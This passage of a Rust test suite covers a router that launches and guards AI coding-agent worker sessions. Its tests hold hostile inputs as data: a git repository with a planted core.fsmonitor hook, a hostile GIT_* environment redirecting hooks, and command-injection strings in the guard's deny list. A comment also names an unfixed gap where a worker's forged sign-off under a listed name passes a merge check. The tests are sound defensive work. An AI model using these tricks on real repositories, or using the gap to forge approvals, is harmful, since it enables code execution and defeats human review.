    git(l.main.parent().unwrap(), &["init", "-q", "--bare", evil.to_str().unwrap()]);
    let hook = l.main.parent().unwrap().join("fsmonitor.sh");
    std::fs::write(&hook, format!("#!/bin/sh\ntouch '{}'\n", marker.display())).unwrap();
    std::fs::set_permissions(&hook, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    git(&evil, &["config", "core.fsmonitor", hook.to_str().unwrap()]);
    git(&evil, &["config", "core.bare", "false"]);
    let link = l.wt.join(".git");
    let good = std::fs::read_to_string(&link).unwrap();
    std::fs::write(&link, format!("gitdir: {}\n", evil.display())).unwrap();
    let _ = common::cmd("git").args(["status", "--porcelain"]).current_dir(&l.wt).output().unwrap();
    assert!(marker.exists(), "the scratch repository did not show the threat");
    std::fs::remove_file(&marker).unwrap();

    // facts: the worker is reported, its worktree not read
    let mut rows = l.sessions();
    rows.push(worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "idle"}), None, &[]));
    l.set_sessions(&rows);
    let out = facts(&l, h);
    let b = blocks(&out);
    assert!(b.len() == 1 && b[0].starts_with("w1: DONE · quiet ? · unlinked .git, not read ·") && b[0].ends_with(" · dirty ?"), "{out}");
    assert!(!marker.exists(), "facts ran git in the unlinked worktree");

    // worktree remove refuses such a worktree before any git call there
    let (ok, out) = l.run(&["worktree", "add", "wu/E-X/v"]);
    assert!(ok, "{out}");
    let v = PathBuf::from(field(&out, "path="));
    std::fs::write(v.join(".git"), format!("gitdir: {}\n", evil.display())).unwrap();
    let (ok, out) = l.run(&["worktree", "remove", "wu/E-X/v"]);
    assert!(!ok && out.contains("does not link to this repository as git made it"), "{out}");
    assert!(!marker.exists(), "worktree remove ran git in the unlinked worktree");
    // E-WTCLEAN: no override passes it, whatever its code and ids
    let (ok, out) = l.run(&["worktree", "remove", "wu/E-X/v", "--override", "0123abcd", "dirty-not-needed"]);
    assert!(!ok && out.contains("does not link to this repository as git made it") && v.join(".git").exists(), "{out}");
    assert!(!marker.exists(), "an override ran git in the unlinked worktree");

    // a busy worker there: its refusal block names the worktree unlinked, read by no git
    l.set_sessions(&[
        router_row(&l),
        serde_json::json!({"id": "bz0", "sessionId": "bz0-x", "name": "bz", "cwd": l.wt, "kind": "background", "status": "busy"}),
    ]);
    std::fs::write(&link, format!("gitdir: {}\n", evil.display())).unwrap();
    let (ok, out) = l.run_env(&["stop", "bz"], &[("PATH", &l.fast_path())]);
    let y = refusal_block(&out);
    assert!(!ok && y["refused"][0]["facts"]["branch"].as_str() == Some("unlinked") && y["refused"][0]["facts"]["uncommitted"].as_str() == Some("?"), "{out}");
    assert!(!marker.exists(), "the busy refusal ran git in the unlinked worktree");

    // stop reports it instead of reading its branch
    std::fs::write(&link, &good).unwrap();
    l.set_sessions(&l.sessions().into_iter().filter(|r| r["name"] != "w1").collect::<Vec<_>>());
    let (ok, out) = l.run(&["spawn", "w2", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    std::fs::write(&link, format!("gitdir: {}\n", evil.display())).unwrap();
    let (ok, out) = l.run(&["stop", "w2"]);
    assert!(ok && out.starts_with("STOPPED name=w2 ") && out.trim_end().ends_with(" drift=unlinked"), "{out}");
    assert!(!marker.exists(), "stop ran git in the unlinked worktree");
    std::fs::write(&link, &good).unwrap();
}

/// Blockers 3-4 of the close review: the shipped PUSHED probe fired before anything was pushed
/// (equality with local main), and worker-ops' variant never fired for an epic (equality with the
/// signed tip, which a --no-ff merge does not push). It must be false when staged, false when merged
/// locally, true once pushed.
#[test]
fn pushed_probe_fires_only_after_the_merge_reaches_origin() {
    let cmds = std::fs::read_to_string(root().join("skills/keel-router/references/commands.md")).unwrap();
    let line = cmds.lines().find(|l| l.trim_end().ends_with("echo PUSHED")).expect("no PUSHED probe in commands.md");
    let probe = line.strip_prefix("until ").unwrap().split("; do").next().unwrap();
    let ops = std::fs::read_to_string(root().join("skills/keel-router/references/worker-ops.md")).unwrap();
    let row = ops.lines().find(|l| l.starts_with("| pushes")).unwrap();
    assert!(row.contains("merge-base --is-ancestor <tip> origin/<b>"), "worker-ops push probe drifted from commands.md: {row}");

    let d = TempDir::new().unwrap();
    let origin = d.path().join("origin.git");
    let main = d.path().join("main");
    git(d.path(), &["init", "-q", "--bare", "-b", "main", origin.to_str().unwrap()]);
    git(d.path(), &["clone", "-q", origin.to_str().unwrap(), main.to_str().unwrap()]);
    git(&main, &["commit", "-q", "--allow-empty", "-m", "base"]);
    git(&main, &["push", "-q", "origin", "main"]);
    git(&main, &["switch", "-q", "-c", "epic/E-X"]);
    git(&main, &["commit", "-q", "--allow-empty", "-m", "epic work"]);
    let t = String::from_utf8(git(&main, &["rev-parse", "HEAD"]).stdout).unwrap().trim().to_string();
    git(&main, &["switch", "-q", "main"]);
    let fires = || common::cmd("sh").args(["-c", probe]).env("MAIN", &main).env("T", &t).output().unwrap().status.success();

    assert!(!fires(), "PUSHED fired when the action was only staged");
    git(&main, &["merge", "-q", "--no-ff", "-m", "merge epic", "epic/E-X"]);
    assert!(!fires(), "PUSHED fired before the push");
    git(&main, &["push", "-q", "origin", "main"]);
    assert!(fires(), "PUSHED did not fire after the push");
}

/// Bounded wait for a condition another process brings about.
fn until(what: &str, mut cond: impl FnMut() -> bool) {
    let t = Instant::now();
    while !cond() {
        assert!(t.elapsed() < BOUND, "timed out waiting for {what}");
        std::thread::sleep(Duration::from_millis(10));
    }
}

/// A watch run by a test, its polls stepped through the `sleep` shim.
struct Stepped {
    child: std::process::Child,
    dir: PathBuf,
}

impl Stepped {
    /// Block until the watch has judged poll n and is sleeping; panics with its line if it returned instead.
    fn at(&mut self, n: u32) {
        self.at_within(n, BOUND)
    }

    fn at_within(&mut self, n: u32, bound: Duration) {
        let polls = || std::fs::read_to_string(self.dir.join("polls")).ok().and_then(|s| s.trim().parse::<u32>().ok());
        let t = Instant::now();
        while polls() != Some(n) {
            if self.child.try_wait().unwrap().is_some() {
                let mut out = String::new();
                std::io::Read::read_to_string(self.child.stdout.as_mut().unwrap(), &mut out).unwrap();
                panic!("watch returned before poll {n}: {out}");
            }
            assert!(t.elapsed() < bound, "watch never reached poll {n}");
            std::thread::sleep(Duration::from_millis(10));
        }
    }

    fn go(&self, n: u32) {
        std::fs::write(self.dir.join(format!("go-{n}")), "").unwrap();
    }

    /// The one line the watch prints once released from its last poll.
    fn line(self) -> String {
        let o = self.output();
        assert!(o.status.success(), "{o:?}");
        String::from_utf8(o.stdout).unwrap()
    }

    /// Everything the process left once released from its last poll; panics after BOUND.
    fn output(self) -> Output {
        self.output_within(BOUND)
    }

    fn output_within(mut self, bound: Duration) -> Output {
        let t = Instant::now();
        while self.child.try_wait().unwrap().is_none() {
            assert!(t.elapsed() < bound, "watch never returned");
            std::thread::sleep(Duration::from_millis(10));
        }
        let read = |p: Option<&mut dyn std::io::Read>| {
            let mut b = Vec::new();
            if let Some(p) = p {
                p.read_to_end(&mut b).unwrap();
            }
            b
        };
        let stdout = read(self.child.stdout.as_mut().map(|p| p as &mut dyn std::io::Read));
        let stderr = read(self.child.stderr.as_mut().map(|p| p as &mut dyn std::io::Read));
        Output { status: self.child.wait().unwrap(), stdout, stderr }
    }
}

/// However a test ends, its watch and the `sleep` shim under it end with it.
impl Drop for Stepped {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
        stop_shims(&self.dir);
    }
}

/// Tells every `sleep` shim of a stopped watch to exit, whoever its parent is now.
fn stop_shims(dir: &Path) {
    let _ = std::fs::write(dir.join("stopped"), "");
}

/// Unit (E-TESTOPT epic review round 1): a shim whose $PPID stays alive, as when its watch was killed
/// before the shim read it and an adopter that `kill -0` reaches took it, still exits once the test
/// stops the watch. The test process stands in for that adopter: it is the shim's parent here.
#[test]
fn a_sleep_shim_whose_parent_outlives_its_watch_exits_once_the_watch_is_stopped() {
    let d = TempDir::new().unwrap();
    sleep_shim(d.path());
    let dir = d.path().join("steps");
    std::fs::create_dir_all(&dir).unwrap();
    let mut shim = common::cmd(d.path().join("shim/sleep")).arg("60").env("STEP_DIR", &dir).env("STUB_OWNER", std::process::id().to_string()).spawn().unwrap();
    until("the shim to park at poll 1", || std::fs::read_to_string(dir.join("polls")).is_ok_and(|s| s.trim() == "1"));
    stop_shims(&dir);
    let t = Instant::now();
    while shim.try_wait().unwrap().is_none() {
        if t.elapsed() > Duration::from_secs(2) {
            let _ = shim.kill();
            let _ = shim.wait();
            panic!("a shim whose parent is alive kept waiting after its watch was stopped");
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    assert_eq!(std::fs::read_to_string(dir.join("exited")).unwrap().trim(), shim.id().to_string());
}

/// A command bounded by BOUND: a hung script fails the test instead of hanging it. Returns whether it succeeded, then stdout then stderr.
fn bounded(mut c: Command) -> (bool, String) {
    let mut p = c.stdout(Stdio::piped()).stderr(Stdio::piped()).spawn().unwrap();
    let t = Instant::now();
    while p.try_wait().unwrap().is_none() {
        if t.elapsed() > BOUND {
            p.kill().unwrap();
            panic!("{c:?}: no result within {BOUND:?}");
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    let o = p.wait_with_output().unwrap();
    (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
}

/// E-ROUTER3.W10: a start the CLI refuses (an untrusted worktree: "Workspace not trusted") or one that
/// never shows in the session list is DEAD, with the CLI's own text, and exits 1.
#[test]
fn a_start_the_cli_refuses_is_reported_dead_with_its_reason() {
    let l = launcher();
    let wt = l.wt.to_str().unwrap();
    let why = "Workspace not trusted. Run `claude` in the worktree once and accept the trust prompt, then retry.";
    std::fs::write(l.state.join("refuse"), format!("{why}\n")).unwrap();
    let (ok, out) = l.run(&["spawn", "n", wt, ".router/briefs/b.md", "opus"]);
    assert!(!ok && out.starts_with("DEAD name=n exit=1 snapshot=") && out.contains(why), "{out}");
    std::fs::remove_file(l.state.join("refuse")).unwrap();

    // E-ROUTER3.W10 review r1 B1: a session list the CLI fails to give is no list, never "no sessions":
    // spawn must not take the name as free, nor stop report the worker gone
    std::fs::write(l.state.join("agents-ok"), "0").unwrap();
    let started = l.starts("n");
    for args in [vec!["spawn", "n", wt, ".router/briefs/b.md", "opus"], vec!["stop", "n"]] {
        let (ok, out) = l.run(&args);
        assert!(!ok && out.contains("cannot list sessions (claude agents --json)"), "{args:?}: {out}");
    }
    assert_eq!(l.starts("n"), started, "a failed listing started a worker");

    // review r2: a listing that fails once the session has started reports it as possibly running,
    // with its snapshot, never as refused before any start
    std::fs::write(l.state.join("agents-ok"), "1").unwrap();
    let (ok, out) = l.run(&["spawn", "n", wt, ".router/briefs/b.md", "opus"]);
    assert!(!ok && out.starts_with("UNLISTED name=n exit=0 snapshot=") && out.contains("backgrounded") && out.contains("the session may be running"), "{out}");
    std::fs::remove_file(l.state.join("agents-ok")).unwrap();
    assert!(l.sessions().iter().any(|r| r["name"] == "n"), "the stub did start it");
    l.set_sessions(&[]);

    // listed never: the launcher's polls run through an instant `sleep`
    std::fs::write(l.state.join("unlisted"), "").unwrap();
    let path = l.fast_path();
    let (ok, out) = l.run_env(&["spawn", "n", wt, ".router/briefs/b.md", "opus"], &[("PATH", &path)]);
    assert!(!ok && out.starts_with("DEAD name=n exit=0 ") && out.contains("backgrounded"), "{out}");
}

/// E-ROUTER3.W10: `stop` closes the named idle worker of this repository by its id, `claude stop` then
/// `claude rm`, and refuses everything else before calling the CLI: a busy worker (stopping cuts its
/// turn), an unlisted name, a session outside this repository's worktrees, an interactive session, an
/// ambiguous name.
#[test]
fn stop_stops_then_removes_this_repositorys_idle_worker_by_id() {
    let l = launcher();
    let brief = ".router/briefs/b.md";
    assert!(l.run(&["spawn", "a", l.wt.to_str().unwrap(), brief, "opus"]).0);
    assert!(l.run(&["spawn", "b", l.wt2.to_str().unwrap(), brief, "opus"]).0);
    let mut rows = l.sessions();
    let id = |n: &str| rows.iter().find(|r| r["name"] == n).unwrap()["id"].as_str().unwrap().to_string();
    let (a, b) = (id("a"), id("b"));
    rows.iter_mut().find(|r| r["name"] == "b").unwrap()["status"] = "busy".into();
    let wt = l.wt.to_str().unwrap();
    rows.push(serde_json::json!({"id": "c0", "sessionId": "c0-x", "name": "c", "cwd": "/elsewhere", "kind": "background", "status": "idle"}));
    rows.push(serde_json::json!({"id": "d0", "sessionId": "d0-x", "name": "d", "cwd": wt, "kind": "interactive", "status": "idle"}));
    rows.push(serde_json::json!({"id": "e0", "sessionId": "e0-x", "name": "e", "cwd": wt, "kind": "background", "status": "idle"}));
    rows.push(serde_json::json!({"id": "e1", "sessionId": "e1-x", "name": "e", "cwd": wt, "kind": "background", "status": "idle"}));
    l.set_sessions(&rows);
    let before = calls(&l.state).len();
    let path = l.fast_path();
    for (name, why) in [
        (
            "b",
            "stop b refused: worker b is still busy (quiet ?m): stopping it would cut its turn; override after the checks below, or ask the owner".to_string(),
        ),
        ("z", "worker z is not running".to_string()),
        ("c", "c runs outside this repository's worktrees (/elsewhere)".to_string()),
        ("d", "d is not a background session".to_string()),
        ("e", "more than one session is named e".to_string()),
    ] {
        let (ok, out) = l.run_env(&["stop", name], &[("PATH", &path)]);
        assert!(!ok && out.contains(&why), "{name}: {out}");
    }
    assert!(calls(&l.state)[before..].iter().all(|(_, c)| c[0] == "agents"), "a refused stop called the CLI");

    let (ok, out) = l.run(&["stop", "a"]);
    assert!(ok, "{out}");
    let sid = rows.iter().find(|r| r["name"] == "a").unwrap()["sessionId"].as_str().unwrap().to_string();
    assert_eq!(out, format!("STOPPED name=a id={a} session={sid}\n"));
    let tail: Vec<Vec<String>> = calls(&l.state).into_iter().map(|(_, c)| c).filter(|c| c[0] != "agents").collect();
    assert_eq!(tail[tail.len() - 2..], [vec!["stop".to_string(), a.clone()], vec!["rm".to_string(), a]]);
    assert!(l.sessions().iter().all(|r| r["name"] != "a") && l.sessions().iter().any(|r| r["name"] == "b"));

    // review r2: Claude Code lists a blocked session (rate-limited, or waiting on its user) with a
    // state and no status. E-WSANDBOX.W7 C9 (owner, 2026-11-28): such a dead worker is stopped and
    // removed at once, without the busy wait, and its STOPPED line names the state; busy stays the owner's
    let mut more = rows.clone();
    more.push(serde_json::json!({"id": "f0", "sessionId": "f0-x", "name": "f", "cwd": wt, "kind": "background", "state": "blocked"}));
    more.push(serde_json::json!({"id": "g0", "sessionId": "g0-x", "name": "g", "cwd": wt, "kind": "background", "status": "waiting", "waitingFor": "permission prompt", "state": "blocked"}));
    l.set_sessions(&more);
    for (name, state, id) in [("f", "blocked", "f0"), ("g", "waiting", "g0")] {
        let n0 = calls(&l.state).len();
        let (ok, out) = l.run_env(&["stop", name], &[("PATH", &path)]);
        assert!(ok && out.starts_with(&format!("STOPPED name={name} id={id} session={id}-x state={state}")), "{name}: {out}");
        let new: Vec<Vec<String>> = calls(&l.state)[n0..].iter().map(|(_, c)| c.clone()).collect();
        assert_eq!(new.iter().filter(|c| c[0] == "agents").count(), 1, "{name}: stop waited on a session that is not busy");
        assert_eq!(
            new.iter().filter(|c| c[0] != "agents").cloned().collect::<Vec<_>>(),
            [vec!["stop".to_string(), id.into()], vec!["rm".to_string(), id.into()]],
            "{name}"
        );
    }
    // E-ROUTER3.W5 (W8 result): a finished review worker listed idle with state blocked is stopped
    more.push(serde_json::json!({"id": "h0", "sessionId": "h0-x", "name": "h", "cwd": wt, "kind": "background", "status": "idle", "state": "blocked"}));
    l.set_sessions(&more);
    let (ok, out) = l.run_env(&["stop", "h"], &[("PATH", &path)]);
    assert!(ok && out.starts_with("STOPPED name=h id=h0 "), "{out}");
    let tail: Vec<Vec<String>> = calls(&l.state).into_iter().map(|(_, c)| c).filter(|c| c[0] != "agents").collect();
    assert_eq!(tail[tail.len() - 2..], [vec!["stop".to_string(), "h0".into()], vec!["rm".to_string(), "h0".into()]]);
    l.set_sessions(&rows);

    // review r2: the busy wait follows the worker's id, never another session that takes its name,
    // and a listing that fails inside the wait stops it
    std::fs::write(l.state.join("swap"), "").unwrap();
    let (ok, out) = l.run_env(&["stop", "b"], &[("PATH", &path)]);
    assert!(!ok && out.contains("worker b left the session list while busy; nothing to stop"), "{out}");
    assert!(calls(&l.state).iter().all(|(_, c)| c[0] != "stop" || c[1] != "new0"), "stop closed the session that took the name");
    std::fs::remove_file(l.state.join("swap")).unwrap();
    l.set_sessions(&rows);
    std::fs::write(l.state.join("agents-ok"), "1").unwrap();
    let (ok, out) = l.run_env(&["stop", "b"], &[("PATH", &path)]);
    assert!(!ok && out.contains("cannot list sessions (claude agents --json)"), "{out}");
    std::fs::remove_file(l.state.join("agents-ok")).unwrap();

    // review r1 I1: a busy worker whose session ends while stop waits is gone, said at once, not after 30s
    std::fs::write(l.state.join("vanish"), "").unwrap();
    let n0 = calls(&l.state).len();
    let (ok, out) = l.run_env(&["stop", "b"], &[("PATH", &path)]);
    assert!(!ok && out.contains("worker b left the session list while busy; nothing to stop"), "{out}");
    assert_eq!(calls(&l.state).len() - n0, 2, "stop kept polling a gone session");
    std::fs::remove_file(l.state.join("vanish")).unwrap();
    l.set_sessions(&rows);

    // live run 2026-11-11: a worker's report arrives while its turn is still ending, so the router's
    // stop right after it finds the worker busy; stop waits (bounded) for the turn to end
    std::fs::write(l.state.join("settle"), "").unwrap();
    let (ok, out) = l.run_env(&["stop", "b"], &[("PATH", &path)]);
    assert!(ok && out.starts_with(&format!("STOPPED name=b id={b} ")), "{out}");
}

/// E-ROUTER3.W10 (owner ruling 2026-11-11): `wait` and `send` are gone, with every file under
/// .router/out: a spawn and a stop leave only the brief and its run dir. E-ROUTER3.W8 (owner ruling
/// 2026-11-11, probe P3 i): the old `resume <name> <sid> <worktree> <brief>` is gone. E-WSANDBOX.W5:
/// `resume <name>` and `status [<name>]` are modes again, taking nothing but a name.
#[test]
fn launcher_has_only_its_modes_and_writes_no_out_dir() {
    let l = launcher();
    for args in [vec!["wait", "n"], vec!["send", "n", ".router/briefs/b.md"], vec!["brief", "n", ".router/briefs/b.md"]] {
        let o = l.cmd(&args, &[]).output().unwrap();
        assert_eq!(o.status.code(), Some(2), "{args:?}");
        assert!(String::from_utf8_lossy(&o.stderr).contains("spawn|stop|resume|status|prune|worktree|watchdog"), "{args:?}: {o:?}");
    }
    let o = l.cmd(&["resume", "n", "0b8a4f4e-1c2d-4e5f-8a9b-0c1d2e3f4a5b", l.wt.to_str().unwrap(), ".router/briefs/b.md"], &[]).output().unwrap();
    assert_eq!(o.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&o.stderr).contains("resume <name>"), "{o:?}");
    assert_eq!(calls(&l.state).len(), 0, "an unknown mode called the CLI");
    assert!(l.run(&["spawn", "n", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    l.stop("n");
    let mut entries: Vec<String> = std::fs::read_dir(l.main.join(".router")).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).collect();
    entries.sort();
    assert_eq!(entries, ["briefs", "runs"]);
    assert_eq!(std::fs::read_dir(l.main.join(".router/runs")).unwrap().count(), 1);
}

/// E-ROUTER3.W10: the router's launcher shapes are spawn and stop in plain words; `wait` and `send`
/// are gone, E-ROUTER3.W8's `resume` with a session id and paths too (E-WSANDBOX.W5's `resume <name>`
/// passes: router_guard_admits_resume_and_status_by_name_alone), and nothing else of the script passes.
#[test]
fn router_guard_admits_spawn_and_stop_and_refuses_wait_send_and_a_resume_with_arguments() {
    for ok in [
        "scripts/router-worker.sh spawn w1 /Users/o/Keel-x .router/briefs/w1.md opus",
        "scripts/router-worker.sh spawn w1 /Users/o/Keel-x .router/briefs/w1.md opus --review",
        "scripts/router-worker.sh stop w1",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for no in [
        "scripts/router-worker.sh resume w1 0b8a4f4e-1c2d-4e5f-8a9b-0c1d2e3f4a5b /Users/o/Keel-x .router/briefs/w1-r2.md",
        "scripts/router-worker.sh wait w1",
        "scripts/router-worker.sh send w1 .router/briefs/w1-r2.md",
        "scripts/router-worker.sh brief w1 .router/briefs/w1-r2.md",
        "scripts/router-worker.sh kill w1",
        "scripts/router-worker.sh stopx w1",
        "scripts/router-worker.sh stop \"w1\"",
        "scripts/router-worker.sh stop $HOME",
        "scripts/router-worker.sh stop ../w1",
        "scripts/router-worker.sh stop w1; kill 1",
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
}

/// A worker's Bash call as Claude Code 2.1.288 delivered it from a `claude --bg --agent worker` session
/// (E-ROUTER3.W10 probe P2; ids and paths replaced): agent_type is "worker", so the router guard
/// passes it untouched, and the session's own permission mode travels with it.
const CAPTURED_BG_WORKER_BASH: &str = r#"{"session_id":"s","transcript_path":"/t.jsonl","cwd":"/w","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"acceptEdits","agent_type":"worker","hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"printenv PROBE_MARK","description":"Check PROBE_MARK environment variable"},"tool_use_id":"u1"}"#;

#[test]
fn router_guard_leaves_a_background_workers_calls_alone() {
    assert_eq!(guard_event(serde_json::from_str(CAPTURED_BG_WORKER_BASH).unwrap()), None);
}

/// E-ROUTER3.W10: the settings allow exactly the launcher shapes the guard admits; `wait` and `send`
/// are gone from both. E-ROUTER3.W8: `worktree add|remove` are in. E-WSANDBOX.W5: `resume <name>`
/// and `status [<name>]` are in.
#[test]
fn settings_allow_exactly_the_launcher_shapes_the_guard_admits() {
    let modes: Vec<String> = settings()["permissions"]["allow"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|a| a.as_str().unwrap().strip_prefix("Bash(scripts/router-worker.sh ").map(|m| m.trim_end_matches(" *)").trim_end_matches(')').to_string()))
        .collect();
    // E-WSANDBOX.W7 C10: prune, bare
    assert_eq!(modes, ["spawn", "stop", "resume", "status", "status", "prune", "watchdog start", "watchdog stop", "worktree add", "worktree remove"]);
    assert_eq!(bash("scripts/router-worker.sh prune"), None, "the guard refuses the allowed prune");
    assert_eq!(bash("scripts/router-worker.sh status"), None, "the guard refuses the allowed bare status");
    for (m, arg) in [
        ("resume", "w1"),
        ("status", "w1"),
        ("watchdog start", "r1"),
        ("watchdog stop", "r1"),
        ("worktree add", "epic/E-X"),
        ("worktree remove", "wu/E-X/w1-a"),
    ] {
        assert_eq!(bash(&format!("scripts/router-worker.sh {m} {arg}")), None, "the guard refuses the allowed {m}");
    }
}

/// One router tool call through the PreToolUse command `checkout`'s .claude/settings.json wires, run
/// as Claude Code runs it; Some(reason) = denied, None = allowed.
fn wired_guard(checkout: &Path, tool: &str, input: serde_json::Value) -> Option<String> {
    let s: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(checkout.join(".claude/settings.json")).unwrap()).unwrap();
    let cmd = s["hooks"]["PreToolUse"][0]["hooks"][0]["command"].as_str().unwrap();
    let event = serde_json::json!({"agent_type": "router", "tool_name": tool, "tool_input": input, "cwd": checkout});
    let mut p = common::cmd("/bin/sh")
        .args(["-c", cmd])
        .env("CLAUDE_PROJECT_DIR", checkout)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    std::io::Write::write_all(&mut p.stdin.take().unwrap(), event.to_string().as_bytes()).unwrap();
    decision(&event, p.wait_with_output().unwrap())
}

/// A repository with one commit, for the GIT_* variables of `hostile_git_env` to name.
fn decoy(dir: &Path) {
    std::fs::create_dir_all(dir).unwrap();
    git(dir, &["init", "-q", "-b", "main"]);
    std::fs::write(dir.join("f"), "x").unwrap();
    git(dir, &["add", "f"]);
    git(dir, &["commit", "-qm", "other"]);
}

/// Everything in `decoy` a git call that followed an inherited GIT_* into it could change.
fn decoy_state(decoy: &Path) -> Vec<Vec<u8>> {
    let mut v: Vec<Vec<u8>> = ["config", "index", "HEAD"].iter().map(|f| std::fs::read(decoy.join(".git").join(f)).unwrap()).collect();
    v.push(git(decoy, &["for-each-ref"]).stdout);
    v.push(git(decoy, &["worktree", "list", "--porcelain"]).stdout);
    v
}

/// What a shell started from another repository's git hook inherits: GIT_DIR, GIT_WORK_TREE and
/// GIT_INDEX_FILE naming `decoy`, plus an author, an editor and a config override.
fn hostile_git_env(decoy: &Path) -> Vec<(&'static str, String)> {
    let o = decoy.display();
    vec![
        ("GIT_DIR", format!("{o}/.git")),
        ("GIT_WORK_TREE", o.to_string()),
        ("GIT_INDEX_FILE", format!("{o}/.git/index")),
        ("GIT_AUTHOR_NAME", "leak".into()),
        ("GIT_EDITOR", "leak".into()),
        ("GIT_CONFIG_PARAMETERS", "'core.hookspath'='/leak'".into()),
    ]
}

/// E-ROUTERFIX e2e (W5), extended by E-ROUTER3.W7 to the router's whole current flow, in a scratch
/// clone of Keel's own tree with the working tree's router files laid over it, keel's hooks
/// installed and the stub claude. Every router call passes the settings-wired guard and runs exactly
/// as judged, with HOME inside the temp dir and every launcher and watch call under GIT_* naming a
/// decoy repository: worktree add (epic, then WU, through keel's post-checkout hook), watchdog start, a
/// worker spawned in plan mode with the fixed grant, the router's messages to it, the watchdog's
/// tick, stop, a --review worker, a sign-off the worker forges as itself refused by the merge hook at
/// 8·manual-review, worktree remove and watchdog stop. Not covered: a note forged as a name the
/// target's roster lists on the username tier passes check 8 (DEC-48 item 4, open by owner ruling).
#[test]
fn epic_e2e_router_drives_a_granted_worker_in_a_seeded_worktree_to_its_end() {
    let d = TempDir::new().unwrap();
    let base = d.path().canonicalize().unwrap();
    let c = base.join("c");
    common::self_clone(root(), &c);
    for f in [
        "scripts/router-worker.sh",
        "scripts/router-guard.jq",
        "scripts/router-file-guard.sh",
        "scripts/router-watch.sh",
        ".claude/settings.json",
        ".gitworktreecopy",
    ] {
        std::fs::copy(root().join(f), c.join(f)).unwrap();
    }
    // the launcher reads [router] from the clone's HEAD: carry the working tree's policy over
    std::fs::copy(root().join(".keel/config.toml"), c.join(".keel/config.toml")).unwrap();
    git(&c, &["add", ".keel/config.toml"]);
    git(&c, &["commit", "-qm", "policy", "--allow-empty"]);
    let keel = Path::new(env!("CARGO_BIN_EXE_keel"));
    assert!(common::cmd(keel).args(["hooks", "install"]).current_dir(&c).output().unwrap().status.success());
    let other = base.join("other");
    decoy(&other);
    let decoy_before = decoy_state(&other);
    let hostile = hostile_git_env(&other);
    let watch_env = [hostile.clone(), vec![("ROUTER_WATCH_MAX", "0".into())]].concat();
    let home = base.join("home");
    std::fs::create_dir_all(&home).unwrap();
    common::git_shim(&base.join("shim"));
    // E-WTCOPY.W1: the clone holds app/pnpm-lock.yaml, so worktree add runs pnpm: a stub that does
    // nothing keeps the e2e off the network, and the seed store stays in this test's temp folder.
    std::fs::write(base.join("shim/pnpm"), "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(base.join("shim/pnpm"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    std::fs::create_dir_all(base.join("tmp")).unwrap();
    let path = format!("{}:{}", base.join("shim").display(), common::path_with(keel.parent().unwrap()));
    let stub = base.join("claude");
    stub_claude(&stub);
    let state = base.join("state");
    std::fs::create_dir_all(&state).unwrap();
    let l = Launcher { main: c.clone(), wt: base.join("c-E-X-e2e"), wt2: base.join("c-E-X"), stub: stub.clone(), state: state.clone(), _d: d };
    l.set_sessions(&[serde_json::json!({"id": "r100", "sessionId": "r100-x", "name": "r1", "cwd": c, "kind": "background", "status": "idle"})]);
    let printed = std::cell::RefCell::new(String::new());
    let router = |cmd: &str, env: &[(&str, String)]| -> (bool, String) {
        assert_eq!(wired_guard(&c, "Bash", serde_json::json!({ "command": cmd })), None, "guard denied {cmd:?}");
        let mut p = common::cmd("/bin/sh");
        p.args(["-c", cmd])
            .current_dir(&c)
            .env("ROUTER_CLAUDE", &stub)
            .env("STUB_STATE", &state)
            .env("HOME", &home)
            .env("XDG_CONFIG_HOME", home.join(".config"))
            .env("PATH", &path)
            .env("TMPDIR", base.join("tmp"))
            .envs(env.iter().map(|(k, v)| (k, v)));
        let r = bounded(p);
        printed.borrow_mut().push_str(&r.1);
        r
    };
    let launch = |cmd: &str| {
        let (ok, out) = router(cmd, &hostile);
        assert!(ok, "{cmd}: {out}");
        out
    };
    let watch = |cmd: &str| {
        let (ok, out) = router(cmd, &watch_env);
        assert!(ok, "{cmd}: {out}");
        out
    };
    let text = |o: &Output| format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
    let hooked = |dir: &Path, a: &[&str]| -> Output {
        common::cmd("git").args(a).current_dir(dir).env("PATH", &path).env("HOME", &home).envs(common::TESTER).output().unwrap()
    };
    let rev = |r: &str| String::from_utf8(git(&c, &["rev-parse", r]).stdout).unwrap().trim().to_string();

    // 1 · R19's probe: the launcher's git resolves the clone, never the decoy the environment names;
    // the WU worktree gets the worker persona from the committed tree
    let m = c.display();
    let out = launch("scripts/router-worker.sh worktree add epic/E-X");
    assert!(out.ends_with(&format!("WORKTREE path={m}-E-X branch=epic/E-X base=main tip={}\n", rev("main"))), "{out}");
    let out = launch("scripts/router-worker.sh worktree add wu/E-X/e2e");
    assert!(out.ends_with(&format!("WORKTREE path={m}-E-X-e2e branch=wu/E-X/e2e base=epic/E-X tip={}\n", rev("epic/E-X"))), "{out}");
    assert_eq!(decoy_state(&other), decoy_before, "worktree add reached the decoy");
    assert!(l.wt.join(".claude/agents/worker.md").is_file());

    // 2 · the watchdog starts in the router's checkout; its prompt hook runs as the session runs it
    let out = launch("scripts/router-worker.sh watchdog start r1");
    assert!(out.starts_with("RUNNING name=watchdog-r1 ") && out.ends_with(" router=r1 model=haiku every=5m\n"), "{out}");
    let (dir, a) = watchdog_argv(&state, "r1");
    assert_eq!(dir, c.to_str().unwrap());
    let (prompt_hook, tool_hook) = watchdog_hooks(&a);
    let sys_path = common::path().to_string();
